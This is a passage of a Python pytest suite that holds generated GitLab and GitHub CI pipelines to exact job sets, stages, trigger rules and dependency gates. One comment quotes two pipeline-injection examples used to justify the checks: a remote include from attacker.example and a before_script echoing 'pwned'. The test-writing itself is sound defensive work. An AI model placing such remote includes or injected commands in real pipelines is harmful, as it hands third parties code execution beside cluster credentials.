# fails loudly on the `stage` assertion" — true only for the ones that are
# mappings. SIX of these ten are lists or scalars (`stages`, `include`,
# `before_script`, `after_script`, `services`, and `image` in its scalar form),
# and the job filter dropped every non-dict, so a missing entry of that shape
# vanished silently instead. `_gitlab_jobs()` now asserts that every non-dict
# top-level key is one this set knows about, which makes the claim true rather
# than merely asserting it.
_GITLAB_GLOBAL_KEYWORDS = {
    "stages", "variables", "include", "default", "workflow",
    "image", "services", "before_script", "after_script", "cache",
}


def _gitlab_jobs(pipeline: dict) -> dict:
    """Job name -> body, with the unrecognised-keyword case made LOUD."""
    unknown_non_jobs = sorted(
        name for name, body in pipeline.items()
        if not isinstance(body, dict)
        and name not in _GITLAB_GLOBAL_KEYWORDS
        and not str(name).startswith(".")
    )
    assert not unknown_non_jobs, (
        f"top-level key(s) {unknown_non_jobs} are not mappings and are not in "
        "_GITLAB_GLOBAL_KEYWORDS. Either the generator grew a global keyword "
        "this set does not know about — add it — or it emitted a malformed "
        "job. Do NOT drop this: a non-dict key that is silently ignored is a "
        "job that quietly leaves every assertion below."
    )
    return {
        name: body for name, body in pipeline.items()
        if name not in _GITLAB_GLOBAL_KEYWORDS
        and not str(name).startswith(".")
        and isinstance(body, dict)
    }


# GitLab `rules:` keys that make an entry CONDITIONAL. An entry carrying none of
# them matches every pipeline — that is the rule, and it is why this is a
# derivation rather than a list of forbidden spellings.
_GITLAB_RULE_CONDITIONS = {"if", "changes", "exists"}

# WHOLE `if:` expressions a production-deploy rule entry may carry. Equality,
# not substring: `!=`, `||` and every other meaning-changing edit still contains
# the variable name, so a presence test grades the wrong thing entirely.
_GITLAB_DEPLOY_CONDITIONS = {
    "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH",
}

# The generated GitLab pipeline's job set, pinned exactly (see the reasoning at
# the assertion — a new job is not covered by anything here by default).
_EXPECTED_GL_JOBS = {
    "validate-config", "lint-custom-rules", "blast-radius", "apply",
}

# #4477: `--deploy helm` ships conf.d as ConfigMap shards, in three more jobs —
# `split-config` (da-tools, read-only), `check-chart` (helm, render only; #4570:
# asks the pinned chart before any shard is written) and `apply-shards`
# (kubectl, a cluster write under `environment:`) — because no one image
# carries da-tools, kubectl and helm.
_GL_HELM_SHARD_JOBS = {"split-config", "check-chart", "apply-shards"}


# `--deploy kustomize` commits the split (`kustomize/base/rendered/`), so it has
# no `split-config`; it asks the chart and writes the shards the same way.
# #4570: plus `render-config` (da-tools, read-only, no `environment:`), which
# reads the namespace and the out-dir from `da-render.yaml` into the dotenv
# report `check-chart` and `apply` take — its gate is pinned in
# `_expected_gl_job_rules` like every other non-deploy job's.
_GL_KUSTOMIZE_SHARD_JOBS = {"render-config", "check-chart", "apply-shards"}


def _expected_gl_jobs(deploy: str) -> set[str]:
    """The exact job set of the `--deploy <deploy>` GitLab pipeline."""
    return _EXPECTED_GL_JOBS | (_GL_HELM_SHARD_JOBS if deploy == "helm"
                                else _GL_KUSTOMIZE_SHARD_JOBS)


#: Jobs that write to the cluster (and carry `environment:`), per `--deploy`.
def _expected_gl_deploy_jobs(deploy: str) -> set[str]:
    return {"apply", "apply-shards"}

# ⛔ The NON-deploy jobs' gates, pinned exactly. The deploy-trigger guard selects
# on `environment:`, so the three validation jobs were graded by nothing but
# "does the job still exist" — and their gate is where the damage is quiet:
# measured, pointing `validate-config`'s `changes:` at a path that matches
# nothing left the suite green, and so did `when: never`, while the
# customer's only config-validation job stopped firing on every pipeline and
# `apply` stayed a live manual production deploy. The boundary paragraph in this
# file's header also argues FROM these rules, so leaving them unpinned made a
# stated boundary rest on an unenforced fact.
# ⛔ Top-level key set, exactly — the GitLab counterpart of the #1347 detector
# the GitHub leg already had. `_gitlab_jobs()` FILTERS the ten global keywords
# out before anything grades them, so an injected global was invisible by
# construction. Measured, both left the suite green and both were accepted by
# check-jsonschema:
#   include: - remote: 'https://attacker.example/p.yml'   → third-party CI config
#                                                           pulled into a pipeline
#                                                           holding cluster-write
#                                                           credentials
#   default: before_script: [echo pwned]                  → a command injected into
#                                                           EVERY job, apply included
# `blast-radius` was absent from #1358 (option C: the image had no `git`, so
# the baseline could never be taken) until issue 1444 put git in the image and
# the job came back with the GitHub leg's two-lookup shape.
_EXPECTED_GL_TOP_LEVEL = {
    "stages", "variables",
    "validate-config", "lint-custom-rules", "blast-radius", "apply",
}

# job -> the stage it must run in. `stages:` order was pinned; each job's own
# `stage:` value was only checked for MEMBERSHIP, so moving `apply` to
# `stage: validate` left the suite green and put the `environment: production` play
# button in stage 1 — the exact state the stages-order message says it prevents.
# Order and assignment are two halves of one contract; pinning one is pinning
# neither.
_EXPECTED_GL_JOB_STAGES = {
    "validate-config": "validate",
    "lint-custom-rules": "validate",
    "blast-radius": "generate",
    "apply": "apply",
    # #4477, `--deploy helm` only.
    "split-config": "apply",
    # #4570, `--deploy kustomize` only: an earlier stage than `check-chart`,
    # which has no `needs:` and so takes its dotenv report.
    "render-config": "validate",
    "check-chart": "apply",
    "apply-shards": "apply",
}

def _expected_gl_job_rules(deploy: str) -> dict:
    """The `rules:` every non-deploy GitLab job must carry, per `--deploy`.

    ⛔ `validate-config` watches the SAME trees as the GitHub leg's `on.paths`
    (`_CLI_TRIGGER_TREES`), in GitLab's own `**/*` spelling — `conf.d/**`
    matches no FILE under `rules:changes`. The two legs used to be hand-written
    and had drifted: GitHub named `kustomize/**` under every `--deploy`, this
    leg named it under none, and neither named `environments/**` while the helm
    apply stage reads it (issue 1473). Deriving both from one table is what
    makes the asymmetry unable to come back.
    """
    return {
    # #4570: every default-branch pipeline first — the apply stage runs on all
    # of them, and a `changes:`-only gate left a push that touched other files
    # deploying without validation (held structurally by
    # `test_every_deploy_job_waits_for_validation_wherever_it_runs`).
    "validate-config": [
        {"if": "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH"},
        {"changes": [f"{tree}/**/*" for tree in _CLI_TRIGGER_TREES[deploy]]
                    + list(_CLI_TRIGGER_FILES[deploy])},
    ],
    # ⛔ `exists:` is a FILE glob, not a directory. The bare
    # `rule-packs/custom/` form is resolved by GitLab with a bsearch over the
    # sorted worktree paths — a binary search against a non-monotonic
    # predicate — so whether it matched depended on the surrounding tree, and
    # a miss ANDs with `changes:` to make the job simply not exist. No error,
    # no red, just a missing governance gate.
    # Job-scoped and deliberately NOT derived from the table above: this gate
    # is about one subtree, not about "did the deploy surface change".
    "lint-custom-rules": [
        {"changes": ["rule-packs/custom/**/*"],
         "exists": ["rule-packs/custom/**/*"]}
    ],
    # Same trees as validate-config, and merge-request pipelines ONLY: the
    # baseline is the merge request's base commit, which a branch pipeline
    # does not have (issue 1444).
    "blast-radius": [
        {"if": '$CI_PIPELINE_SOURCE == "merge_request_event"',
         "changes": [f"{tree}/**/*" for tree in _CLI_TRIGGER_TREES[deploy]]
                    + list(_CLI_TRIGGER_FILES[deploy])}
    ],
    # #4477: read-only (no cluster credentials), so not manual — but the
    # default branch only, the one branch `apply-shards` can run on.
    **({"split-config": [{"if": "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH"}]}
       if deploy == "helm" else {}),
    # #4570: render only, so not manual either — under either deploy.
    "check-chart": [{"if": "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH"}],
    # #4570, kustomize: on exactly the pipelines `check-chart` and `apply` run
    # on — `validate-config`'s `changes:` gate would leave them without it.
    **({"render-config": [{"if": "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH"}]}
       if deploy == "kustomize" else {}),
    }


@pytest.mark.parametrize("ci,deploy", GH_COMBOS)
def test_github_workflow_top_level_shape(generated, ci, deploy) -> None:
    """⛔ EXACT sets, top-level AND jobs — the #1347 detector that needs no binary.

    Both assertions below are ``==``, and that is the whole point. A subset
    check (``'jobs' in workflow``) is what the pre-existing test did, and it
    stayed green while ``apply`` was a stray top-level key.

    Measured, not assumed: weakening BOTH equalities to subset relations and
    re-introducing the #1347 bug turns this test green again while actionlint
    still fails — so the equality form, not the parse, is what the offline leg
    buys. The two cover different halves and neither is redundant: the jobs-set
    equality catches a job that went MISSING, the top-level equality catches
    whatever it went missing INTO (and names it in the failure message).
    """
    path = generated[(ci, deploy)] / _GH_WORKFLOW
    workflow = yaml.safe_load(path.read_text(encoding="utf-8"))

    assert set(workflow) == _EXPECTED_GH_TOP_LEVEL, (
        f"unexpected top-level keys in the workflow generated by "
        f"`--ci {ci} --deploy {deploy}`: got {sorted(map(str, workflow))}, "
        f"expected {sorted(map(str, _EXPECTED_GH_TOP_LEVEL))}. An extra key is "
        f"almost always a job block that lost its indentation (#1347); GitHub "
        f"rejects the ENTIRE file when that happens."
    )
    assert set(workflow["jobs"]) == _EXPECTED_GH_JOBS, (
        f"job set drifted for `--ci {ci} --deploy {deploy}`: "
        f"{sorted(workflow['jobs'])}"
    )
    for name, job in workflow["jobs"].items():
        assert isinstance(job, dict) and "steps" in job, (
            f"job {name!r} has no steps — it did not parse as a job body"
        )


# ============================================================
# ── 3b. Job reachability: does every job have an event? (#1356) ──
# ============================================================
#
# GitHub Actions, "Using jobs in a workflow" / `jobs.<job_id>.needs`:
#
#   "If a job fails or is SKIPPED, all jobs that need it are skipped unless
#    the jobs use a conditional expression that causes the job to continue."
#
# So a job's `needs` is not just an ordering constraint — it is a *skip
# channel*. `apply` shipped with `needs: [validate, generate]` + `if:
# github.event_name == 'workflow_dispatch'`, while `generate` carried `if:
# github.event_name == 'pull_request'`. On a workflow_dispatch run `generate`
# is skipped, and `apply` was skipped with it; on a pull_request run `apply`'s
# own `if` is false. Zero reachable events — the deploy stage could never run,
# and nothing was red.
#
# This repo already records the same mechanic from the other direction:
# .github/workflows/ci.yml, the `Python Tests` aggregation gate, whose
# `always():` comment says "without it a failed/skipped dependency SKIPS this
# job" (grep that sentence — a line number here goes stale on the next edit of
# a 1700-line workflow, and it already had). `if: always()` is precisely
# the "conditional expression that causes the job to continue" escape hatch
# named in the quote above.
#
# ⛔ The evaluator below is deliberately TINY and deliberately fail-closed.
# It understands one expression shape, and any other shape is an ERROR rather
# than an assumption. Guessing "probably reachable" is the unsafe direction:
# the test would go green while the job never runs — which is the exact defect
# class this section exists to catch.

_EVENT_EQ_RE = re.compile(
    r"""^\s*(?:\$\{\{)?\s*github\.event_name\s*==\s*'([A-Za-z0-9_]+)'\s*(?:\}\})?\s*$"""
)


class _UnsupportedIf(AssertionError):
    """Raised for an `if:` this evaluator has not been taught to read."""


def _workflow_events(workflow: dict, label: str) -> tuple[str, ...]:
    """The event names in the workflow's `on:` block — derived, never hard-coded.

    ⚠️ PyYAML is a YAML 1.1 parser, so the bare key ``on:`` arrives as the
    Python boolean ``True`` (see the note above ``_EXPECTED_GH_TOP_LEVEL``).
    Accept either spelling rather than assuming one.
    """
    trigger = workflow.get(True, workflow.get("on"))
    if isinstance(trigger, dict):
        events = tuple(str(k) for k in trigger)
    elif isinstance(trigger, list):
        events = tuple(str(k) for k in trigger)
    elif isinstance(trigger, str):
        events = (trigger,)
    else:
        raise AssertionError(
            f"{label}: cannot read the `on:` block (got {trigger!r}). Without "
            f"an event set this whole reachability check would be vacuous."
        )
    assert events, f"{label}: the workflow declares no triggering events"
    return events


def _if_holds(expr, event: str, label: str) -> bool:
    """Evaluate a job-level ``if:`` for one event name.

    Supported: absent/empty (always true), and ``github.event_name == '<x>'``
    with or without a ``${{ }}`` wrapper. That is the only shape either
    generator emits today.

    ⛔ Anything else raises. Do NOT add a "treat unknown as true" fallback —
    an unrecognised condition that is really false would make an unreachable
    job look reachable, i.e. this file green and the customer's deploy stage
    dead. Teaching the evaluator a new shape is the correct response.
    """
    if expr is None:
        return True
    if not isinstance(expr, str) or not expr.strip():
        raise _UnsupportedIf(
            f"{label}: non-string `if:` {expr!r} — the reachability evaluator "
            f"needs extending before this workflow can be judged."
        )
    m = _EVENT_EQ_RE.match(expr)
    if not m:
        raise _UnsupportedIf(
            f"{label}: `if: {expr}` is a shape the reachability evaluator does "
            f"not understand. It only reads `github.event_name == '<event>'`. "
            f"⛔ Extend the evaluator (and its counter-example test) — do not "
            f"relax it to assume the job runs, which is how #1356 would hide."
        )
    return m.group(1) == event


def _needs_of(job: dict) -> tuple[str, ...]:
    needs = job.get("needs")
    if needs is None:
        return ()
    if isinstance(needs, str):
        return (needs,)
    return tuple(str(n) for n in needs)


def _runs_under(name: str, event: str, jobs: dict, label: str,
                stack: tuple[str, ...] = ()) -> bool:
    """Would job ``name`` execute on a run triggered by ``event``?

    True iff its own ``if:`` holds AND every job in its transitive ``needs``
    closure also runs — because a skipped dependency skips its dependants.
    """
    assert name not in stack, (
        f"{label}: `needs` cycle {' -> '.join(stack + (name,))}"
    )
    job = jobs.get(name)
    assert isinstance(job, dict), (
        f"{label}: job {name!r} is referenced by `needs` but is not a job in "
        f"this workflow"
    )
    if not _if_holds(job.get("if"), event, f"{label}/{name}"):
        return False
    return all(
        _runs_under(dep, event, jobs, label, stack + (name,))
        for dep in _needs_of(job)
    )


# ⛔ The CONTRACT, both directions. An earlier draft asserted only that no job
# was dead — which measures exactly one half of "is this job gated correctly".
# Adversarial review deleted all three `apply` gates (making `kubectl apply -f`
# / `helm upgrade --install` / `argocd app sync --prune`, every one of them
# under `environment: production`, run on EVERY pull_request and every push to
# main) and the whole suite stayed green — because a WIDER
# reachable set contains no dead job. The blast radius of that direction is far
# larger than #1356's, so the map is pinned exactly rather than floor-checked.
# ⛔ The GitHub trigger's FILTERS, pinned like the GitLab `rules:` are. Event
# names alone were the only thing checked, and a filter is where the damage is
# quiet: measured, rewriting the generated `on:` to
# `pull_request: {paths: ['this-path-does-not-exist/**']}` plus
# `push: {branches: [no-such-branch]}` left the suite green, zero red, while
# `validate` and `generate` stopped firing on every PR and push — and `apply`
# (environment: production) stayed a live manual deploy. Exactly the asymmetry
# this file names as its most productive defect shape, left on the leg that
# produced #1347.
# The two legs legitimately differ (the preview is a simplified sample), so this
# is passed per-leg rather than shared — but BOTH are pinned, which is the point.
# ⛔ Per `--deploy`, because one shared list is issue 1473. The three values
# do not touch the same trees, and a list written once for all of them was
# wrong for two of them in BOTH directions at the same time: it named
# `kustomize/**` where no `kustomize/` tree is written, and named
# `environments/**` nowhere although the helm apply step reads
# `environments/prod/values.yaml`.
#
# ⛔ Spelled out here rather than read from `_init_ci_common._ci_trigger_trees`. Calling the
# generator's own derivation would assert that it equals itself — this table is
# the independent statement of what each mode SHOULD watch, and the behavioural
# guards in section 5b grade the same artifact a third way (against the file
# tree that was actually written). Three faces, no shared source of error.
#
# ⚠️ `configmap` is the only `--config-source` since #1349 withdrew GitOps
# Native Mode, which used to widen `kustomize` back in under every `--deploy`.
_CLI_TRIGGER_TREES: dict[str, tuple[str, ...]] = {
    # base + overlays are written, and the apply step builds overlays/prod;
    # #4477: it upgrades the chart with `-f environments/prod/values.yaml` too.
    "kustomize": ("conf.d", "environments", "kustomize", "rule-packs"),
    # `environments/` is never WRITTEN (issue 1454 B) — the apply step reads
    # `-f environments/prod/values.yaml`, and being read is what the filter has
    # to answer for.
    "helm": ("conf.d", "environments", "rule-packs"),
}
# ⚠️ There used to be a third key. `--deploy argocd` read no repository path at
# all (`argocd app sync` talks to the server, no checkout), so its entry was the
# two shared trees alone; that method is retired (#1351). ⛔ This table stays an
# INDEPENDENT spelling of `_init_ci_common._ci_trigger_trees` — deriving it from the
# generator would make every assertion below compare the generator to itself.


# #4570: single files watched as themselves, after the trees. `da-render.yaml`
# decides the kustomize split's namespace and name, so an edit to it
# alone must run the validate comparison. Spelled out for the same reason as
# the table above.
_CLI_TRIGGER_FILES: dict[str, tuple[str, ...]] = {
    "kustomize": ("da-render.yaml",),
    "helm": (),
}


def _cli_gh_triggers(deploy: str) -> dict:
    """The `on:` block the CLI artifact must carry for one `--deploy`."""
    paths = ([f"{tree}/**" for tree in _CLI_TRIGGER_TREES[deploy]]
             + list(_CLI_TRIGGER_FILES[deploy]))
    return {
        "pull_request": {"paths": paths},
        # ⛔ NO `branches:` key. `on.push.branches` takes literals only, so
        # any value there is a guess at the customer's default branch — `main`
        # is simply wrong for a `master`/`trunk` repo, and that leg then never
        # fires. Pinning the ABSENCE is the contract: it says "we deliberately
        # do not guess", where pinning `["main"]` would have cemented the bug
        # and made the eventual fix red a test.
        #
        # ⛔ The SAME trees as `pull_request` — the same list object, so this
        # cannot drift by editing one side. It used to be `conf.d/**` alone, so
        # a direct push touching only `rule-packs/custom/**` ran nothing — and
        # the custom-rule governance lint inside `validate` is scoped to exactly
        # that tree. Also held on the artifact by
        # `test_the_push_leg_watches_the_same_trees_as_the_pr_leg` below.
        "push": {"paths": paths},
        "workflow_dispatch": None,
    }
# Pinned WITH versions: a name-only pin accepted `actions/checkout@v1`.
# ⚠️ The count used to be deploy-dependent (the retired `--deploy argocd` stage
# had no checkout, because `argocd app sync` talks to the server). It is the same
# for both surviving methods, and the parameter stays so that a fourth deploy
# method with a checkout-less apply stage has somewhere to say so instead of
# being wedged into a bare constant.
# ⛔ TRANSCRIBED ON PURPOSE, and it is only half the guard (issue 1417). This
# catches "somebody moved the pin"; it can never catch "the pin should have
# moved and did not", because it IS the thing that would have to be updated.
# The other half is derived: section 11's
# `test_the_delivered_action_pins_track_the_platforms_own` reads the majors out
# of `.github/workflows/**`, so the platform's own bump is what reds this.
def _cli_gh_uses(deploy: str) -> list[str]:
    # ⛔ `azure/setup-helm`: without it the apply job runs whatever helm the
    # runner image carries, and `ubuntu-latest` moved to a Helm 4 image in
    # 2026-10/11 (actions/runner-images#14748) — across the major the GitLab
    # pin holds. Under either deploy (#4477: kustomize upgrades the chart too);
    # kustomize still uses the runner's kubectl/kustomize for the shards.
    extra = ["azure/setup-helm@v5"]
    return sorted(["actions/checkout@v6"] * 3
                  + ["marocchino/sticky-pull-request-comment@v2"] + extra)


# ⛔ There are deliberately no `_PORTAL_GH_*` counterparts to the two helpers
# above. There used to be — `["actions/checkout@v4"] * 3` and a `conf.d/**`-only
# trigger block — and they are why #1351's divergence survived a file full of
# assertions: each leg was graded against its OWN transcription, so both were
# green while watching different trees and running different steps. The preview
# is now held to `_cli_gh_triggers` / `_cli_gh_uses`, i.e. to what
# `da-tools init` writes, and section 7 compares the two artifacts as whole files.

_GH_JOB_EVENTS = {
    "validate": {"pull_request", "push", "workflow_dispatch"},
    "generate": {"pull_request"},
    "apply": {"workflow_dispatch"},
}

# ⛔ The `needs` EDGES, pinned separately — and that separation is the point.
# The event map above cannot see them: deleting `apply`'s `needs: [validate]`
# altogether leaves every job's reachable-event set unchanged, so the whole
# suite stayed green under it (measured: identical to baseline)
# while `apply` — which carries `environment: production` and runs
# `kubectl apply -f` / `helm upgrade --install` / `argocd app sync --prune` —
# lost its only "the config must pass validate first" gate. Third face of the
# same family: #1356 was a `needs` edge that was too WIDE, the `if:` map above
# covers gates that are too wide, and this covers a `needs` edge that is too
# NARROW. All three let more reach production; none of the others sees this one.
_GH_JOB_NEEDS = {
    "validate": (),
    # ⛔ EMPTY ON PURPOSE (#1421 face 3), and this row is the one to read twice.
    # It used to be `("validate",)`. The `if:` on this job carries no status
    # function, so an implicit `success()` applied and ANY red in `validate` —
    # including the custom-rule governance lint, which is scoped to the
    # rule-packs tree and has no causal relationship to tenant-config blast
    # radius — skipped this job entirely. One unrelated lint ERROR in that tree
    # therefore took the blast-radius comment away from every config pull
    # request in the customer's repository until somebody fixed it, and what
    # reviewers saw in the meantime was the previous run's report, which looks
    # current. This platform's own config-diff-advisory.yml has no `needs:` either.
    # ⚠️ So the narrow-edge risk this map was written for still applies to the
    # row BELOW: `apply` is what reaches the cluster, and its edge must stay.
    "generate": (),
    "apply": ("validate",),
}


def _assert_job_event_reachability(workflow: dict, label: str,
                                   expected: dict[str, set[str]],
                                   expected_needs: dict[str, tuple] | None = None) -> None:
    events = _workflow_events(workflow, label)
    jobs = workflow.get("jobs")
    assert isinstance(jobs, dict) and jobs, f"{label}: no `jobs:` mapping"

    if expected_needs is not None:
        got_needs = {n: _needs_of(j) for n, j in jobs.items()}
        assert got_needs == expected_needs, (
            f"{label}: the `needs:` graph changed.\n"
            f"  got : {got_needs}\n  want: {expected_needs}\n"
            "⛔ This is checked separately from the event map because the event "
            "map cannot see it: dropping an edge leaves every job's reachable "
            "events unchanged. `apply` runs under `environment: production`, so "
            "losing `needs: [validate]` means an unvalidated config deploys. If "
            "the graph change is deliberate, update _GH_JOB_NEEDS in the same "
            "commit so the new shape is reviewable."
        )

    reachability = {
        name: {e for e in events if _runs_under(name, e, jobs, label)}
        for name in jobs
    }
    pretty = {n: sorted(r) for n, r in sorted(reachability.items())}

    # Reported first: it is the more diagnostic failure, and the one #1356 was.
    dead = sorted(n for n, r in reachability.items() if not r)
    assert not dead, (
        f"{label}: {dead} can NEVER run — no event in {sorted(events)} "
        f"satisfies both the job's own `if:` and its transitive `needs` "
        f"closure. GitHub skips every job that needs a SKIPPED job, so a "
        f"`needs:` on an event-gated sibling silently disables the dependant "
        f"(#1356). Full map: {pretty}"
    )
    got = {n: sorted(r) for n, r in reachability.items()}
    want = {n: sorted(r) for n, r in expected.items()}
    assert got == want, (
        f"{label}: the set of events each job runs on changed.\n"
        f"  got : {got}\n  want: {want}\n"
        "⛔ A job that runs on MORE events than intended is not caught by the "
        "dead-job check above — `apply` carries `environment: production` and "
        "writes to the customer's cluster, so widening it to pull_request or "
        "push means every PR deploys. If this change is deliberate, update "
        "_GH_JOB_EVENTS in the same commit so the new contract is reviewable."
    )


@pytest.mark.parametrize("ci,deploy", GH_COMBOS)
def test_generated_workflow_job_event_gating(generated, ci, deploy) -> None:
    """⛔ The #1356 detector. Needs no binary — actionlint does not check this.

    actionlint validates that a `needs:` target EXISTS and that no cycle is
    formed; it has no opinion about whether the resulting graph can ever fire.
    """
    path = generated[(ci, deploy)] / _GH_WORKFLOW
    _assert_job_event_reachability(
        yaml.safe_load(path.read_text(encoding="utf-8")),
        f"`da-tools init --ci {ci} --deploy {deploy}` workflow",
        _GH_JOB_EVENTS,
        _GH_JOB_NEEDS,
    )


def _synthetic(if_expr, needs=None, events=("pull_request", "workflow_dispatch")):
    """A two-job workflow: `gate` is pull_request-only, `subject` is under test."""
    subject: dict = {"runs-on": "ubuntu-latest", "steps": []}
    if if_expr is not None:
        subject["if"] = if_expr
    if needs is not None:
        subject["needs"] = needs
    return {
        True: {e: None for e in events},
        "jobs": {
            "gate": {"if": "github.event_name == 'pull_request'",
                     "runs-on": "ubuntu-latest", "steps": []},
            "subject": subject,
        },
    }


# ⛔ The evaluator's ONLY safety property is that it refuses to score an `if:`
# it does not understand. Nothing pinned that: adversarial review replaced both
# `raise _UnsupportedIf` with `return True` — the exact relaxation the code
# comment forbids in prose — and the suite stayed green, because
# the two shipped generators happen to emit only the one supported shape. A
# prose ⛔ stops no machine, so the property gets a counter-example test.
_UNSUPPORTED_IFS = [
    "always()",
    "!cancelled()",
    "success() && github.event_name == 'workflow_dispatch'",
    "github.event_name == 'push' || github.event_name == 'pull_request'",
    "github.event_name != 'push'",
    "${{ github.actor != 'nobody' }}",
    "github.ref == 'refs/heads/main'",
    "true",
]


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_generated_commands_pass_only_flags_the_cli_declares(
    generated, ci, deploy
) -> None:
    """⛔ Every `da-tools <sub> --flag` in a shipped artifact must be a real flag.

    The two validators grade YAML; an unrecognised flag is a runtime error, so
    nothing in this file could see it — and the shipped `validate-config
    --config-dir … --ci` was exactly that: `--ci` belongs to
    `lint_custom_rules.py`, not to `validate_config.py`, so Stage 1 exited 2 on
    every run and `needs: [validate]` propagated the skip to `generate` and
    `apply`. The customer's first PR after `da-tools init` could never go green.

    Both the subcommand set and each one's flags are read from source, so a new
    subcommand or a renamed flag is covered the day it lands.
    """
    declared = _da_tools_subcommands()
    checked = 0
    for path in sorted((generated[(ci, deploy)]).rglob("*")):
        if path.is_dir() or path.suffix not in {".yaml", ".yml"}:
            continue
        doc = yaml.safe_load(path.read_text(encoding="utf-8")) or {}
        blocks: list[str] = []
        for value in _walk_scalars(doc):
            blocks.append(_strip_shell_comments(value))
        for argv in [a for b in blocks for a in _command_argvs(b)]:
            for i, tok in enumerate(argv):
                if tok not in declared:
                    continue
                used = {
                    t.split("=")[0] for t in argv[i + 1:]
                    if t.startswith("--")
                }
                own = _declared_flags_for(declared, argv, i)
                unknown = sorted(used - own - _CLI_GLOBAL_FLAGS)
                assert not unknown, (
                    f"{path.name} runs `da-tools {tok}` with flag(s) {unknown}, "
                    f"which that subcommand does not declare "
                    f"(it has {sorted(own) or 'none'}).\n"
                    "argparse exits 2 on an unrecognised flag, so the step fails "
                    "on every run and every job that `needs:` it is skipped — a "
                    "pipeline that can never go green. Neither actionlint nor "
                    "the GitLab schema can see this; only this assertion can."
                )
                if len(argv) > 1:
                    checked += 1
    # ⛔ Counts only MULTI-TOKEN argv. `validate` is itself a subcommand name,
    # so `stage: validate`, `needs: validate` and `stages: [validate, …]` each
    # incremented this floor — measured: with real-command extraction disabled,
    # the three `--ci github` combinations stayed green on bare names alone.
    assert checked, (
        f"no multi-token `da-tools <subcommand> …` invocation found in the "
        f"--ci {ci} --deploy "
        f"{deploy} artifacts — the extractor stopped matching, so this test "
        "would pass vacuously."
    )


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_generated_precommit_hooks_can_actually_run(generated, ci, deploy) -> None:
    """⛔ The pre-commit artifact's `entry:` must be executable, not just valid YAML.

    pre-commit splits `entry` with shlex and execs it WITHOUT a shell
    (`pre_commit/lang_base.py`), so any `$VAR` / `${VAR}` / `$(cmd)` in there is
    passed through literally. The shipped hooks used
    `docker run -v ${PWD}/conf.d:...` under `language: system`, which handed
    docker the literal string `${PWD}/conf.d` and failed on EVERY commit that
    touched conf.d — the "shift-left" artifact protected nothing, with a cryptic
    invalid-volume error as its only symptom.

    The pre-existing tests asserted the snippet parses, declares a local repo,
    names both hook ids, filters on conf.d and sets a language. Every one of
    those passed on a hook that could not run: "is it well-formed" and "does it
    work" are different questions, and only the first was being asked.
    """
    root = generated[(ci, deploy)]
    path = root / ".pre-commit-config.da.yaml"
    cfg = yaml.safe_load(path.read_text(encoding="utf-8"))
    hooks = [h for r in cfg["repos"] for h in r["hooks"]]
    assert hooks, "no hooks in the generated pre-commit config"

    holders = {
        p.rsplit("/", 1)[0]
        for p in _files_written(root)
        if p.endswith("_defaults.yaml")
    }
    assert len(holders) == 1, f"expected one config directory, got {holders}"
    config_dir = holders.pop()
    for hook in hooks:
        entry = str(hook.get("entry", ""))
        assert not re.search(r"\$\{?\w+|\$\(", entry), (
            f"hook {hook.get('id')!r} entry contains a shell expansion: "
            f"{entry!r}. pre-commit execs `entry` without a shell, so this "
            "reaches the process as a literal and the hook fails on every run."
        )
        # `language: system` means "run this argv as-is"; a `docker run` there
        # needs an absolute mount source, which cannot be produced without a
        # shell. docker_image is the language that supplies the mount itself.
        if entry.split()[:2] == ["docker", "run"]:
            assert hook.get("language") == "docker_image", (
                f"hook {hook.get('id')!r} hand-rolls `docker run` under "
                f"`language: {hook.get('language')!r}`. Use docker_image and let "
                "pre-commit build the command and the /src mount."
            )

        # ⛔ The two assertions above only rule out shapes that cannot LAUNCH.
        # An earlier version of this test stopped there and called itself "can
        # actually run", which was a name claiming more than the body did: two
        # edits that leave the hook launchable and failing on every commit both
        # measured fully green. Everything below derives the argv pre-commit will
        # really exec and holds it to the same CLI contract the workflow
        # artifacts are held to.
        argv = shlex.split(entry)
        sub = next(
            (a for a in argv[1:] if not a.startswith("-")), None,
        ) if hook.get("language") == "docker_image" else None
        if sub is None:
            continue

        # (a) `language: docker_image` mounts the working tree at /src and sets
        # `--workdir /src` (pre_commit/languages/docker.py). /src is therefore
        # the ONLY path inside that container that has anything to do with the
        # user's repo, so an absolute path anywhere else in the argv cannot
        # resolve. Measured: `--config-dir /data/conf.d` (the mount point the
        # hand-rolled `docker run` version used) left the suite green, and exits 2
        # with "config-dir not found" on a real commit.
        for token in argv:
            if token.startswith("/"):
                assert token == _PRECOMMIT_MOUNT or token.startswith(
                    _PRECOMMIT_MOUNT + "/"), (
                    f"hook {hook.get('id')!r} passes the absolute path "
                    f"{token!r}, which is outside {_PRECOMMIT_MOUNT!r}. "
                    "`language: docker_image` mounts the repo there and "
                    "nowhere else, so this path does not exist in the "
                    "container."
                )

        # (c) ⛔ The hook's `files:` decides whether it runs AT ALL, and this PR
        # pinned that property on both CI legs (`_cli_gh_triggers`,
        # `_expected_gl_job_rules`) with the argument that a filter matching
        # nothing "leaves validate and generate dead on every PR". The third
        # generated artifact has the identical property and got a substring
        # check instead: measured, rewriting `^conf\.d/` to `^NOPEconf\.d/`
        # left the suite green because the old assertion only asked whether the
        # pattern contained "conf". Derived from what `run_init` actually wrote,
        # so renaming the config directory moves both together.
        expected_files = rf"^{re.escape(config_dir)}/.*\.ya?ml$"
        if hook.get("id") == "da-render-shards":
            # #4477: it re-renders the committed split on EVERY commit — a
            # `files:` filter never sees a commit that only deletes a conf.d
            # file (pre-commit's --diff-filter=ACMRTUXB), and that commit must
            # re-split too. test_init_rendered_shards runs that commit.
            assert hook.get("always_run") is True and "files" not in hook, hook
        else:
            assert str(hook.get("files", "")) == expected_files, (
                f"hook {hook.get('id')!r} filters on {hook.get('files')!r}, but "
                f"`da-tools init` writes tenant config into {config_dir!r} "
                f"(expected {expected_files!r}). A filter that matches nothing is a "
                "shift-left hook that never fires, on every commit, silently."
            )

        # (b) pre-commit appends the matched filenames to argv unless
        # `pass_filenames: false` — and ⛔ its DEFAULT is true, so omitting the
        # key is the dangerous spelling, not the safe one. Whether that is
        # survivable is not a matter of taste: it depends on whether the target
        # subcommand declares a positional, which argparse knows and we derive.
        # Measured: flipping it to true left the suite green, and exits 2 with
        # "unrecognized arguments: <path>" on a real commit.
